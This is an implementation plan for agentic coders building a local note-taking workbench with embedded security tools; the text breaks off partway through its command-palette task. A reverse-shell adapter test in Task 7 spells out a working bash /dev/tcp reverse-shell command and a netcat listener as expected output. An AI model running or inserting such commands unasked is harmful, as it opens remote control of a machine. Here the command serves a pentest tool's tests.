# Rootbook Phase 1 Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Replace the note textarea with a CodeMirror 6 editor that has live preview and adds `tool:*` blocks, and add a command palette (Ctrl/⌘ K).
- Every one of the 40 tools gets a block slug.
- Six pilot tools get blocks that save their input and output in the note: JWT, JSON, Base64, URL, timestamp and reverse shell.
- The other 34 tools render inside the note as embedded tools that save nothing yet. Their saved adapters are a follow-up plan (phase 1b).

**Architecture:**
- Pure modules hold everything testable without a view:
  - the slug table
  - block parsing and serialization
  - live-preview ranges
  - block discovery
  - palette ranking
- CodeMirror extensions wrap those modules. Tool blocks are block-replace decorations from a `StateField`. Each widget hosts a React root, and edits made in a widget go back into the document as ordinary transactions.
- That way, autosave, undo and flush-on-hide keep working through the phase 0 save path.

**Tech Stack:** React 19, Vite 8, Vitest 3 with jsdom, js-yaml, and the following CodeMirror packages:
- `@codemirror/state` 6.7.6
- `@codemirror/view` 6.44.3
- `@codemirror/language` 6.13.1
- `@codemirror/lang-markdown` 6.5.3
- `@codemirror/commands` 6.11.2

**Spec:** `docs/adr/0001-workbook-redesign.md` (Decision, Proposed stack, Feature mapping, action item 4) and `docs/superpowers/plans/2026-12-08-rootbook-phase-0-followups.md` ("Fix before it matters": the note editor autosave races).

**Spike result (2026-12-12):** CodeMirror 6 at these versions mounts in jsdom with no polyfills.
- `view.dispatch`, `ensureSyntaxTree` and block widgets that host a React root all work.
- `WidgetType.eq` returning true stops the widget from remounting when the text elsewhere changes.
- Unmounting the React root in `destroy` through `queueMicrotask` produces no warnings.
- If a test still hits `getClientRects is not a function`, stub `Range.prototype.getClientRects` and `getBoundingClientRect` in that test file only.

## Global Constraints

From phase 0, unchanged:
- Product name in the UI and `<title>`: `Rootbook`.
- Nothing leaves the browser.
  - Do not add network calls.
  - The CSP in `index.html` stays as it is (`font-src 'self' data:`, `connect-src 'self'`). CodeMirror's injected `<style>` elements are already allowed by `style-src 'self' 'unsafe-inline'`.
- Do not delete or modify the `lab-workspace-cases` localStorage key.
- Rendered note Markdown always passes through `sanitizeHtml` from `src/utils/htmlSanitizer.js`.
- Do not change files in `src/utils/*` except where a task names them. The tools in `src/tools/*` are mounted, not edited.
- Colour tokens:

  | Token | Light | Dark | Used for |
  |---|---|---|---|
  | `--paper` | `#ffffff` | `#0e1519` | |
  | `--ink` | `#0c1b24` | `#e4ecef` | |
  | `--grid` | `#dbe7f3` | `#18242b` | |
  | `--rule` | `#d3dde4` | `#24333b` | |
  | `--panel` | `#f5f8fb` | `#131d22` | |
  | `--red` | `#d62f26` | `#ff5f52` | findings, severity, destructive |
  | `--blue` | `#2453d1` | `#7ea2ff` | links, tool blocks, focus |
- Type:
  - IBM Plex Sans (400, 500, 600, 700) for the UI.
  - IBM Plex Mono (400, 500) for code and output.
  - Sizes: 14px chrome, 16px note text, 30px note title, 13px mono output.
- Radius: 6px for controls, 8px for blocks, 10px for windows. Use 1px rules, not shadows.

New in phase 1:
- **A block's text is data.** Parse it with `js-yaml` `load(text, { schema: JSON_SCHEMA })` and never evaluate it. A block that cannot be parsed is never rewritten: its raw text stays exactly as the user typed it.
- **HTML from notes reaches the DOM only through `renderPreview`.** Live-preview decorations style and hide Markdown marks. They never inject HTML.
- **Saved block slugs are permanent.** Once this plan ships, a slug in `TOOL_SLUGS` is never renamed or reused, because user notes contain it.
- **Lazy loading:**
  - The editor and CodeMirror load as a lazy chunk, so the main bundle must not grow by more than 15 kB gzip.
  - Embedded tools load through the existing lazy tool modules.
- **Tool blocks never change the page.** A tool rendered inside a block must not change `document.title` or the meta tags.
- Out of scope for phase 1:
  - adapters for the 34 non-pilot tools
  - backlinks and graph view
  - search
  - flow templates
  - export
  - accounts
  - Slash commands in the editor

## Review Focus

1. **Tool output that contains backticks.** XSS and SSTI payloads have runs of three or more. The block must stay one block after save and reload (Task 2, `fence grows past the longest backtick run`).
2. **A block the app cannot read.** This means an unknown slug, malformed YAML, or YAML that is not a mapping. It must show a clear message and an Edit source button, and its text must stay byte-for-byte the same (Task 2 `keeps raw text`, Task 6 `unknown slug shows a message and leaves the text`).
3. **Typing in the note while a block writes its output.** The write must land on the right block even when text was inserted above it, and Undo must revert it (Task 6, `writes to the block at its current position` and `undo reverts a block write`).
4. **Switching notes right after editing a block.** The block edit must be saved to the note it was made in (Task 4, `block edit is saved to its own note after a switch`).
5. **Ctrl/⌘ K while the editor has focus.** The palette opens, the browser default does not run, and Escape returns focus to the editor (Task 9, `opens from inside the editor` and `Escape returns focus`).

---

### Task 1: Tool slug table

**Files:**
- Create: `src/blocks/toolSlugs.js`
- Test: `src/blocks/toolSlugs.test.js`

**Interfaces:**
- Produces:
  - `TOOL_SLUGS: Readonly<Record<string, string>>`, mapping each tool title to its slug.
  - `slugForTitle(title: string) → string | null`
  - `titleForSlug(slug: string) → string | null`

- [ ] **Step 1: Write the failing tests.**
  - `every catalog tool has a slug`: each title in `TOOL_COMPONENT_KEYS` (from `src/data/toolRegistry.js`) has a slug, and `Object.keys(TOOL_SLUGS).length === 40`.
  - `slugs are unique and well formed`: no duplicates, and every slug matches `/^[a-z0-9]+(-[a-z0-9]+)*$/`.
  - `round trips`: `titleForSlug(slugForTitle('JWT Debugger')) === 'JWT Debugger'`, `slugForTitle('JWT Debugger') === 'jwt'`, `titleForSlug('nope') === null`, and `slugForTitle('Nope') === null`.
  - `lookup ignores inherited keys`: `titleForSlug('constructor') === null` and `slugForTitle('toString') === null`.
- [ ] **Step 2: Run** `npx vitest run src/blocks/toolSlugs.test.js`. Expected: FAIL, because the module was not found.
- [ ] **Step 3: Implement** `src/blocks/toolSlugs.js`.
  - Freeze the table.
  - Do lookups with `Object.hasOwn`.
  - Use these slugs exactly:

  | Title | Slug | Title | Slug |
  |---|---|---|---|
  | ROT | `rot` | Base64 | `base64` |
  | URL Encoder | `url` | HTML Encoder | `html-entities` |
  | Hash Generator | `hash` | JWT Debugger | `jwt` |
  | JWT Encoder | `jwt-encode` | JSON Formatter | `json` |
  | YAML Formatter | `yaml` | Markdown Preview | `markdown` |
  | XML Formatter | `xml` | SQL Formatter | `sql-format` |
  | CSV Formatter | `csv` | Color Converter | `color` |
  | CSS Beautifier | `css` | Number Base Converter | `number-base` |
  | UUID Generator | `uuid` | Password Generator | `password` |
  | QR Code Generator | `qr` | Cron Parser | `cron` |
  | Regex Tester | `regex` | Text / JSON Diff Viewer | `diff` |
  | HTTP Headers Parser | `http-headers` | Timestamp Converter | `timestamp` |
  | CSP Generator & Analyzer | `csp` | CORS Analyzer | `cors` |
  | Reverse Shell Generator | `revshell` | XXE Generator | `xxe` |
  | XSS Generator | `xss` | SQL Injection Generator | `sqli` |
  | NoSQL Injection Generator | `nosqli` | GraphQL Injection Generator | `graphql` |
  | SSTI Generator & Analyzer | `ssti` | HTTP Parameter Pollution Generator | `hpp` |
  | SSRF Generator | `ssrf` | Command Injection Generator | `cmdi` |
  | LDAP Injection Generator | `ldapi` | Path Traversal Generator | `path-traversal` |
  | IP Subnet Calculator | `subnet` | Text to DSL | `dsl` |

- [ ] **Step 4: Run** the same command. Expected: PASS.
- [ ] **Step 5: Commit** with the message `feat(blocks): add permanent slugs for the 40 tools`.

### Task 2: Block format

**Files:**
- Create: `src/blocks/blockFormat.js`
- Test: `src/blocks/blockFormat.test.js`

**Interfaces:**
- Consumes: `titleForSlug` from Task 1.
- Produces:
  - `fenceFor(text: string) → string`. Returns a backtick run one longer than the longest run in `text`, with a minimum of 3.
  - `serializeBlock(slug: string, data: { input: object, output: string }) → string`. Returns the whole fenced block with no trailing newline: the opening fence plus `tool:<slug>`, then the YAML body, then the closing fence.
  - `parseBlockBody(body: string) → { ok: true, input: object, output: string } | { ok: false, error: string }`
  - `parseInfo(info: string) → string | null`. Takes the text after the opening fence and returns the slug for `tool:<slug>`, or `null`.

- [ ] **Step 1: Write the failing tests.**
  - `fence grows past the longest backtick run`:
    - `fenceFor('a') === '```'`
    - ``fenceFor('x ```` y') === '`````'``
    - ``serializeBlock('xss', { input: {}, output: '```<script>' })`` starts with `` '````tool:xss\n' `` and ends with `` '\n````' ``.
  - `round trips input and output`:
    - Serialize `{ input: { token: 'a.b.c', mode: 'decode' }, output: 'line1\nline2\n' }`.
    - Strip the first and last lines.
    - `parseBlockBody` must deep-equal the original.
    - Also cover an output containing `: `, `#`, a leading space, and a lone `---`.
  - `empty body reads as defaults`: `parseBlockBody('')` and `parseBlockBody('   \n')` both return `{ ok: true, input: {}, output: '' }`.
  - `keeps raw text`:
    - `parseBlockBody('input: [unclosed')` returns `ok: false`, with an `error` that starts with `Block text is not valid YAML`.
    - `parseBlockBody('- a\n- b')` returns `ok: false`, with `error === 'Block text must be a mapping'`.
    - The function never throws.
  - `does not evaluate tags`: `parseBlockBody('input: !!js/function "function(){}"')` returns `ok: false`.
  - `wrong field types`: `input: 3` returns `ok: false` with `'input must be a mapping'`. `output: [1]` returns `ok: false` with `'output must be text'`. A missing `output` returns `output: ''`.
  - `parseInfo`:
    - `parseInfo('tool:jwt') === 'jwt'`
    - `parseInfo('tool:jwt  ') === 'jwt'`
    - `parseInfo('js') === null`
    - `parseInfo('tool:') === null`
- [ ] **Step 2: Run** `npx vitest run src/blocks/blockFormat.test.js`. Expected: FAIL.
- [ ] **Step 3: Implement** the four functions with `js-yaml`.
  - Read with `load(body, { schema: JSON_SCHEMA })`.
  - Write with `dump({ input, output }, { schema: JSON_SCHEMA, lineWidth: -1, noRefs: true })`, then trim the trailing newline.
- [ ] **Step 4: Run** the same command. Expected: PASS.
- [ ] **Step 5: Commit** with the message `feat(blocks): parse and serialize tool blocks as YAML`.

### Task 3: CodeMirror editor in NotePane

**Files:**
- Modify: `package.json` (add the five `@codemirror/*` packages at the versions in Tech Stack, as dependencies)
- Create:
  - `src/editor/NoteEditor.jsx`
  - `src/editor/editorTestUtils.js`
- Modify:
  - `src/shell/NotePane.jsx`
  - `src/styles/shell/shell.css`
  - `src/shell/NotePane.test.jsx`
  - `src/shell/Shell.test.jsx`
- Test: `src/editor/NoteEditor.test.jsx`

**Interfaces:**
- Produces:
  - `NoteEditor({ value: string, onChange(text: string), apiRef?: { current }, extensions?: Extension[], label: string })` is the default export. It creates one `EditorView` per mount.
    - Set `aria-label` to `label` on `contentDOM`, and set `aria-multiline="true"`.
    - Call `onChange` on every doc-changing transaction.
    - When `value` changes from outside and differs from the doc, replace the whole doc without calling `onChange`.
    - When given `apiRef`, set `apiRef.current = { insertText(text: string), focus() }` and clear it on unmount.
  - `insertText` inserts at the main selection, on its own line (adding a newline before and after when needed), and places the cursor after it.
  - `editorTestUtils.js`:
    - `getEditorView(label: string) → EditorView`. Finds the view with `EditorView.findFromDOM` on the element `screen.getByLabelText(label)` returns.
    - `setEditorText(label: string, text: string)`. Dispatches a full replace inside `act`.
    - `getEditorText(label: string) → string`
- Consumes: none.

- [ ] **Step 1: Install** the packages with `npm install @codemirror/state@6.7.6 @codemirror/view@6.44.3 @codemirror/language@6.13.1 @codemirror/lang-markdown@6.5.3 @codemirror/commands@6.11.2`.
- [ ] **Step 2: Write the failing tests** in `NoteEditor.test.jsx`.
  - `renders with an accessible name`: `getByLabelText('Note text')` is the element with `contenteditable="true"`.
  - `reports edits`: `setEditorText('Note text', 'abc')` calls `onChange('abc')` once.
  - `outside value replaces the doc silently`: rerender with `value="new"`. `getEditorText` returns `'new'` and `onChange` is not called.
  - `insertText puts a block on its own line`: with doc `'a'` and the cursor at the end, `apiRef.current.insertText('```tool:jwt\n```')` gives `'a\n```tool:jwt\n```\n'`.
  - `undo works`: after `setEditorText`, `undo(view)` from `@codemirror/commands` restores the previous text.
- [ ] **Step 3: Run** `npx vitest run src/editor/NoteEditor.test.jsx`. Expected: FAIL.
- [ ] **Step 4: Implement** `NoteEditor.jsx`.
  - Extensions:
    - `markdown()`
    - `history()`
    - `keymap.of([...defaultKeymap, ...historyKeymap, indentWithTab])`
    - `EditorView.lineWrapping`
    - an `EditorView.theme` that uses the tokens: 16px Plex Sans text, Plex Mono for code, and the `--blue` caret and focus ring
    - `props.extensions`
  - Keep `onChange` in a ref, so that a new callback never rebuilds the view.
- [ ] **Step 5: Swap the textarea in `NotePane.jsx`.**
  - Load the editor with `const NoteEditor = React.lazy(() => import('../editor/NoteEditor.jsx'))`, inside `<Suspense fallback={<p className="rb-note__loading">Loading editor…</p>}>`.
  - Use `key={note.id}`, so that each note gets a fresh view and a fresh undo history.
  - `onChange` runs the code `handleBodyChange` runs today, but it receives text instead of an event.
  - Edit and Preview modes stay. Preview still renders through `renderPreview`. In Preview, tool fences render as code blocks.
- [ ] **Step 6: Update the existing tests.**
  - In `NotePane.test.jsx` and `Shell.test.jsx`, replace `fireEvent.change(getByLabelText('Note text'), …)` with `await findByLabelText('Note text')`, then `setEditorText`.
  - Replace `.value` reads with `getEditorText`.
  - Every existing assertion stays: autosave, flush on switch, flush on hide, rename and delete.
- [ ] **Step 7: Run** `npm test`, `npm run lint` and `npm run build`.
  - Expected: all tests pass and lint is clean.
  - The build output lists a separate `NoteEditor-*.js` chunk, and the main `index-*.js` gzip size is within 15 kB of 140.76 kB.
- [ ] **Step 8: Commit** with the message `feat(editor): replace the note textarea with CodeMirror`.

### Task 4: Autosave races in NotePane

**Files:**
- Modify:
  - `src/shell/NotePane.jsx`
  - `src/shell/Shell.jsx`
  - `src/shell/NotePane.test.jsx`

**Interfaces:**
- Consumes: `NoteEditor` and the test utils from Task 3.
- Produces:
  - A new NotePane prop, `onUnsaved(note: Note, body: string, error: Error)`.
  - A new NotePane prop, `draft?: string`. When it is given, it is the starting body in place of `note.body`. NotePane shows the status `Unsaved changes restored` and schedules a save.
  - Shell keeps `drafts: Record<noteId, string>`. It sets an entry on `onUnsaved`, clears the entry once a save of that note succeeds, and passes `draft={drafts[note.id]}`.

- [ ] **Step 1: Write the failing tests** in `NotePane.test.jsx`. Use deferred promises to control timing.
  - `failed save on switch keeps the text`:
    - `onSave` rejects.
    - Type `lost?`, then rerender with another note.
    - `onUnsaved` is called with the first note, `'lost?'` and the error.
  - `draft is restored`:
    - Render with `draft="kept"`.
    - The editor shows `kept`, the status is `Unsaved changes restored`, and `onSave` is called with body `kept` after the autosave delay.
  - `rename waits for the save in flight`:
    - Type `v2` and let the autosave start, holding its promise open.
    - Commit a rename.
    - `onRename` must not be called until the save resolves, and then it is called with body `v2`.
  - `switch during rename saves under the new path`:
    - Start a rename and hold its promise open.
    - Type `more`, rerender with another note, then resolve the rename with the new path.
    - The final `onSave` gets the renamed path and body `more`.
  - `old save never writes status into the new note`:
    - Hold a save of note A open and switch to note B.
    - Reject the save of A.
    - B's status stays `Saved`.
  - `block edit is saved to its own note after a switch` (Review Focus 4):
    - Set the text of A to `` '```tool:jwt\ninput: {}\noutput: x\n```' `` with `setEditorText`, then switch to B straight away.
    - `onSave` is called with A's id and that body.
- [ ] **Step 2: Run** `npx vitest run src/shell/NotePane.test.jsx`. Expected: the new tests fail.
- [ ] **Step 3: Implement.**
  - Keep `savingRef` (the promise of the save in flight) and `renamingRef` (the promise of the rename in flight).
  - `commitRename` awaits `savingRef.current` before it reads the latest body.
  - The unmount cleanup awaits `renamingRef.current` and saves with the note it returns.
  - On failure, the cleanup calls `onUnsaved` instead of only logging.
  - Every `setStatus` after an `await` checks that `currentIdRef.current` is still the note it started with.
  - Wire `drafts` in `Shell.jsx`.
- [ ] **Step 4: Run** `npm test`. Expected: PASS.
- [ ] **Step 5: Update** the "Fix before it matters" section of `docs/superpowers/plans/2026-12-08-rootbook-phase-0-followups.md`, and remove the three autosave race lines it lists.
- [ ] **Step 6: Commit** with the message `fix(notes): close the autosave races around rename and note switch`.

### Task 5: Live-preview decorations

**Files:**
- Create:
  - `src/editor/livePreview.js`
  - `src/editor/livePreview.test.js`
- Modify:
  - `src/editor/NoteEditor.jsx` (add the extension)
  - `src/styles/shell/shell.css`

**Interfaces:**
- Produces:
  - `livePreviewRanges(state: EditorState) → Array<{ from: number, to: number, kind: 'hide' | 'h1' | 'h2' | 'h3' | 'strong' | 'em' | 'code' | 'link' | 'quote' }>`. This is pure and sorted by `from`.
  - `livePreview: Extension`. It turns the ranges into `Decoration.replace({})` for `hide`, and into `Decoration.mark({ class: 'rb-md-<kind>' })` or `Decoration.line` for the others.

- [ ] **Step 1: Write the failing tests.** Use `EditorState.create({ doc, selection, extensions: [markdown()] })` with `ensureSyntaxTree`.
  - `hides heading marks off the cursor line`:
    - `'# Title\n\ntext'` with the cursor on line 3 gives `hide` covering `'# '` and `h1` covering line 1.
    - With the cursor on line 1, there is no `hide`, but `h1` is still there.
  - `strong and em`: `'a **b** _c_'` with the cursor elsewhere hides the four `*` and two `_`, and marks `b` as strong and `c` as em.
  - `inline code and links`:
    - `` 'see `x` and [site](https://a.b)' `` hides the backticks, `[`, and `](https://a.b)`.
    - It marks `x` as code and `site` as link.
  - `fenced code is untouched`: no range lies inside a `FencedCode` node.
  - `selection spanning lines reveals all of them`: a selection from line 1 to line 3 gives no `hide` on lines 1 to 3.
- [ ] **Step 2: Run** `npx vitest run src/editor/livePreview.test.js`. Expected: FAIL.
- [ ] **Step 3: Implement.**
  - Walk the syntax tree over the visible ranges only, using `view.visibleRanges` in the extension and the whole doc in the pure function.
  - Skip the marks on any line that touches a selection range.
  - Node names: `HeaderMark`, `ATXHeading1`–`3`, `EmphasisMark`, `StrongEmphasis`, `Emphasis`, `CodeMark`, `InlineCode`, `LinkMark`, `URL`, `Link`, `Blockquote`, `QuoteMark`, `FencedCode`.
  - The extension is a `ViewPlugin` that rebuilds on `docChanged`, `selectionSet` or `viewportChanged`.
- [ ] **Step 4: Add styles.**
  - `.rb-md-h1` is 30px/600, `.rb-md-h2` 22px/600 and `.rb-md-h3` 18px/600.
  - `.rb-md-code` is 13px Plex Mono on `--panel`.
  - `.rb-md-link` is `--blue`.
  - Links are not clickable in the editor. Preview mode opens them.
- [ ] **Step 5: Run** `npm test` and `npm run lint`. Expected: PASS.
- [ ] **Step 6: Commit** with the message `feat(editor): live preview for headings, emphasis, code and links`.

### Task 6: Tool block widgets

**Files:**
- Create:
  - `src/blocks/findToolBlocks.js`
  - `src/blocks/findToolBlocks.test.js`
  - `src/blocks/adapters.js` (registry only; pilot adapters arrive in Task 7)
  - `src/editor/toolBlocks.jsx`
  - `src/editor/ToolBlockCard.jsx`
  - `src/editor/toolBlocks.test.jsx`
- Modify:
  - `src/editor/NoteEditor.jsx` (add `toolBlocks()`)
  - `src/styles/shell/shell.css`

**Interfaces:**
- Consumes:
  - `parseInfo`, `parseBlockBody`, `serializeBlock` (Task 2)
  - `titleForSlug` (Task 1)
- Produces:
  - `findToolBlocks(state: EditorState) → Array<{ from, to, slug, body, bodyFrom, bodyTo }>`.
    - `from` and `to` span the whole fence, including both fence lines.
    - Only `FencedCode` nodes whose `CodeInfo` parses with `parseInfo` are included.
    - An unclosed fence (one that reaches the end of the document without a closing fence) is excluded.
  - `ADAPTERS: Record<slug, Adapter>`. It is empty in this task. The adapter type is:
    - `slug: string`
    - `fields: Array<{ name: string, label: string, kind: 'text' | 'textarea' | 'select', options?: string[] }>`
    - `defaults: object`
    - `run(input: object) → { output: string } | { error: string }`
  - `toolBlocks() → Extension`
  - Until Task 8, the fallback for a known slug with no adapter is just the text `This tool's input is not saved in the note yet.`
  - `writeBlock(view: EditorView, at: number, data: { input, output }) → boolean`.
    - It finds the block whose `from === at` in the **current** state.
    - It replaces `from..to` with `serializeBlock`, with `userEvent: 'input.tool'`.
    - It returns false and changes nothing when no block starts at `at`.
  - `ToolBlockCard({ slug, parsed, onChange(data), onEditSource })`. It renders one of four things:
    - the adapter form and its output
    - the fallback, when there is no adapter
    - the message `Unknown tool block "<slug>"`
    - the parse error

    Every one of them also has an **Edit source** button.

- [ ] **Step 1: Write the failing tests for `findToolBlocks`.**
  - It finds two blocks.
  - It ignores ` ```js `.
  - It handles a four-backtick fence that contains a triple-backtick line.
  - It excludes an unclosed fence.
  - `bodyFrom..bodyTo` is exactly the YAML text.
- [ ] **Step 2: Write the failing widget tests** in `toolBlocks.test.jsx`. Mount a `NoteEditor` with a test-only adapter registered through a `setAdapters` test hook that `adapters.js` exports.
  - `shows a card instead of the fence text`: the doc's fence text is not in `contentDOM.textContent`, and the card heading `JWT Debugger` is.
  - `cursor inside shows the raw text`: dispatching a selection at `bodyFrom` shows the raw YAML and no card. Moving the selection out brings the card back.
  - `Edit source moves the cursor into the block`.
  - `unknown slug shows a message and leaves the text`: `` ```tool:nope `` shows `Unknown tool block "nope"`, and after the card renders, `getEditorText` is byte-identical.
  - `malformed YAML shows the error and leaves the text`.
  - `writes to the block at its current position`:
    1. Insert `'abc\n'` at position 0 after the card renders.
    2. Change a field in the card.
    3. The doc shows the new input and output in that block, and the inserted text is untouched.
  - `undo reverts a block write`.
  - `typing elsewhere does not remount the card`: focus a field inside the card, insert text at position 0, and the same input element still has focus.
- [ ] **Step 3: Run** `npx vitest run src/blocks/findToolBlocks.test.js src/editor/toolBlocks.test.jsx`. Expected: FAIL.
- [ ] **Step 4: Implement.**
  - **StateField.** A `StateField<DecorationSet>` builds `Decoration.replace({ widget, block: true })` for each block from `findToolBlocks`.
    - It skips any block where some selection head is in `from..to` (inclusive).
    - It rebuilds when the doc or the selection changes.
  - **Widget DOM.**
    - `eq` compares slug and body.
    - `updateDOM(dom)` re-renders the existing root and returns true when the slug matches.
    - `toDOM` creates a root inside a `div.rb-block` and renders `ToolBlockCard`.
    - `destroy` unmounts in `queueMicrotask`.
    - `ignoreEvent()` returns true.
  - **Widget behaviour.**
    - At write time, the widget gets its position with `view.posAtDOM(dom)` and calls `writeBlock`.
    - When the adapter runs, the widget writes the input and the output together.
    - The card header shows the tool title, the slug in mono, an Open in tab button and Edit source.
    - The **Open in tab** button is wired in Task 9.
  - **Styles.** Blocks get a 1px `--blue` rule, an 8px radius, a `--panel` background and 13px mono output.
- [ ] **Step 5: Run** `npm test` and `npm run lint`. Expected: PASS.
- [ ] **Step 6: Commit** with the message `feat(blocks): render tool fences as editable widgets`.

### Task 7: Pilot adapters

**Files:**
- Create:
  - `src/blocks/adapters/jwt.js`
  - `src/blocks/adapters/json.js`
  - `src/blocks/adapters/base64.js`
  - `src/blocks/adapters/url.js`
  - `src/blocks/adapters/timestamp.js`
  - `src/blocks/adapters/revshell.js`
  - `src/blocks/adapters/adapters.test.js`
- Modify: `src/blocks/adapters.js` (register the six adapters)

**Interfaces:**
- Consumes: the `Adapter` type from Task 6.
- Uses these utils unchanged:
  - `decodeJWT` and `formatJSON` from `src/utils/jwtDecoder.js`
  - `formatJSON` and `minifyJSON` from `src/utils/jsonFormatter.js` (they return `{ success, formatted | minified, error }`)
  - `timestampToDate` from `src/utils/timestampConverter.js` (it returns `{ success, iso, utc, error }`)
  - `reverseShellPayloads`, `listenerCommands` and `generatePayload` from `src/utils/reverseShellGenerator.js`
- Produces: `ADAPTERS` with the keys `jwt`, `json`, `base64`, `url`, `timestamp` and `revshell`.

- [ ] **Step 1: Write the failing tests** in `adapters.test.js`.
  - `every adapter matches its slug and has defaults for every field`. Also, `run(defaults)` never throws.
  - `jwt`:
    - Use the token header `{"alg":"HS256","typ":"JWT"}` and payload `{"sub":"1"}`.
    - The output is `'Header\n' + formatJSON(header) + '\n\nPayload\n' + formatJSON(payload)`.
    - A token with 2 parts gives an `error` that contains `Expected 3 parts`.
    - An empty token gives `{ output: '' }`.
  - `json`: with `mode: 'format'`, `'{"a":1}'` gives `'{\n  "a": 1\n}'`. `mode: 'minify'` gives `'{"a":1}'`. `'{'` gives an `error`.
  - `base64`:
    - `encode` turns `'héllo'` into `'aMOpbGxv'`, and `decode` turns it back.
    - `decode` of `'%'` gives `{ error: 'Invalid Base64 input' }`.
  - `url`: `encode` turns `'a b&c'` into `'a%20b%26c'`. `decode` of `'%E0%A4%A'` gives `{ error: 'Invalid URL encoding' }`.
  - `timestamp`: `1700000000` gives `'2023-11-14T22:13:20.000Z\nTue, 14 Nov 2023 22:13:20 GMT'`, which is the ISO line then the UTC line. `'abc'` gives an error.
  - `revshell`:
    - `{ payload: 'Bash TCP (simple)', lhost: '10.0.0.5', lport: '4444', listener: 'netcat' }` gives `'bash -i >& /dev/tcp/10.0.0.5/4444 0>&1\n\nListener\nnc -lvnp 4444'`.
    - An unknown payload name gives an `error`.
    - The `payload` field is a `select` whose options are every payload `name`, in catalog order.
    - The `listener` field is a `select` whose options are the `listenerCommands` keys.
  - `socat output survives a block round trip` (Review Focus 1):
    - With `listener: 'socat'`, the output contains `` `tty` ``.
    - Passing `serializeBlock('revshell', { input, output })`, minus its fence lines, through `parseBlockBody` gives the same output back.
- [ ] **Step 2: Run** `npx vitest run src/blocks/adapters/adapters.test.js`. Expected: FAIL.
- [ ] **Step 3: Implement** the six adapters.
  - **Fields:**
    - `jwt`: `token`, a textarea.
    - `json`: `text` (textarea) and `mode` (select: format, minify).
    - `base64` and `url`: `text` (textarea) and `mode` (select: encode, decode).
    - `timestamp`: `value` (text).
    - `revshell`: `payload` (select), `lhost` (text), `lport` (text) and `listener` (select). The listener's `{LHOST}` and `{LPORT}` are filled the same way as the payload's.
  - **Base64:** encode UTF-8 safely with `TextEncoder`/`TextDecoder` and `btoa`/`atob`.
  - **Empty input** gives `{ output: '' }` for every adapter.
- [ ] **Step 4: Run** `npm test`. Expected: PASS.
- [ ] **Step 5: Add a card test** to `toolBlocks.test.jsx`: `jwt block decodes and saves output`.
  1. Insert `serializeBlock('jwt', { input: { token: '' }, output: '' })`.
  2. Type the test token into the card's Token field.
  3. The doc's block body parses to `input.token === token`, and `output` starts with `'Header\n'`.
- [ ] **Step 6: Commit** with the message `feat(blocks): saved blocks for JWT, JSON, Base64, URL, timestamp and reverse shell`.

### Task 8: Embedded fallback for the other 34 tools

**Files:**
- Create:
  - `src/shell/toolComponents.js` (move `TOOL_COMPONENTS` out of `LegacyView.jsx`)
  - `src/hooks/seoContext.js`
- Modify:
  - `src/shell/LegacyView.jsx`
  - `src/hooks/useSEO.js`
  - `src/editor/ToolBlockCard.jsx`
- Test (both files already exist; add to them):
  - `src/hooks/useSEO.test.jsx`
  - `src/editor/toolBlocks.test.jsx`

**Interfaces:**
- Produces:
  - `TOOL_COMPONENTS: Record<title, LazyComponent>`
  - `SeoContext = React.createContext({ enabled: true })`. When `enabled` is false, `useSEO` does nothing.
- Consumes: `titleForSlug` (Task 1) and `ToolBlockCard` (Task 6).

- [ ] **Step 1: Write the failing tests.**
  - In `useSEO.test.jsx`: `useSEO does nothing inside a disabled SeoContext`. Inside `<SeoContext.Provider value={{ enabled: false }}>`, `document.title` keeps its earlier value.
  - In `toolBlocks.test.jsx`: `tool without an adapter embeds the tool`.
    - `` ```tool:hash\n``` `` renders the Hash Generator UI: `await findByRole('button', { name: 'Generate Hash' })`.
    - It also renders the note `This tool's input is not saved in the note yet.`
    - `document.title` is unchanged.
    - The doc text is unchanged.
- [ ] **Step 2: Run** `npx vitest run src/hooks/useSEO.test.jsx src/editor/toolBlocks.test.jsx`. Expected: the new tests fail.
- [ ] **Step 3: Implement.**
  - **toolComponents.js.** Move the `import.meta.glob` and the `buildToolComponentsFromModules` call into `toolComponents.js`. `LegacyView` imports it from there.
  - **useSEO.** `useSEO` reads `useContext(SeoContext)`, and the effect returns early when `enabled` is false.
  - **ToolBlockCard.**
    - When there is no adapter but `titleForSlug(slug)` exists, it renders `<SeoContext.Provider value={{ enabled: false }}><Suspense fallback="Loading tool…"><Component /></Suspense></SeoContext.Provider>`.
    - It wraps that in an error boundary that shows `This tool could not be displayed.`
    - The body of such a block is left untouched.
- [ ] **Step 4: Run** `npm test`, `npm run lint` and `npm run build`. Expected: PASS.
- [ ] **Step 5: Commit** with the message `feat(blocks): embed tools that have no saved adapter yet`.

### Task 9: Command palette

**Files:**
- Create:
  - `src/shell/palette.js`
  - `src/shell/palette.test.js`
  - `src/shell/CommandPalette.jsx`
  - `src/shell/CommandPalette.test.jsx`
- Modify:
  - `src/shell/Shell.jsx`
  - `src/shell/NotePane.jsx` (pass `apiRef` through to `NoteEditor`)
  - `src/editor/ToolBlockCard.jsx` (wire Open in tab)
  - `src/styles/shell/shell.css`
  - `README.md`
  - `docs/adr/0001-workbook-redesign.md`
  - `docs/superpowers/plans/2026-12-08-rootbook-phase-0-followups.md`

**Interfaces:**
- Consumes:
  - `TOOL_SLUGS` (Task 1)
  - `serializeBlock` (Task 2)
  - `ADAPTERS` (Tasks 6–7)
  - `apiRef.current.insertText` (Task 3)
  - the workspace `open` action
- Produces:
  - `buildCommands({ notes, canInsert }) → Command[]`. A `Command` is `{ id, label, group: 'Notes' | 'Insert block' | 'Tools' | 'Views' | 'Actions', run: { type, ... } }`, and `run` is plain data that the Shell interprets.
  - `rankCommands(commands, query) → Command[]`. The rules:
    - It matches case-insensitive subsequences.
    - The score prefers a prefix, then a word-start match, then shorter labels.
    - An empty query returns `commands` in their original order.
    - It returns at most 50 results.
  - `CommandPalette({ open, commands, onRun(command), onClose })`

- [ ] **Step 1: Write the failing tests** in `palette.test.js`.
  - `builds one entry per note, tool and view`.
  - `Insert block entries only when a note is open`. Each one has the label `Insert <title> block`, and there are 40 of them.
  - `ranks prefix over word-start match`: for `'jw'`, `JWT Debugger` comes before `Insert JWT Debugger block`.
  - `empty query keeps order`.
  - `no match returns an empty list`.
- [ ] **Step 2: Write the failing tests** in `CommandPalette.test.jsx`. Render the full `Shell` with a memory store.
  - `opens with Ctrl+K and Cmd+K`:
    - Fire `keydown` on `window` with `{ key: 'k', ctrlKey: true }`.
    - The dialog `Command palette` is open and the event was `defaultPrevented`.
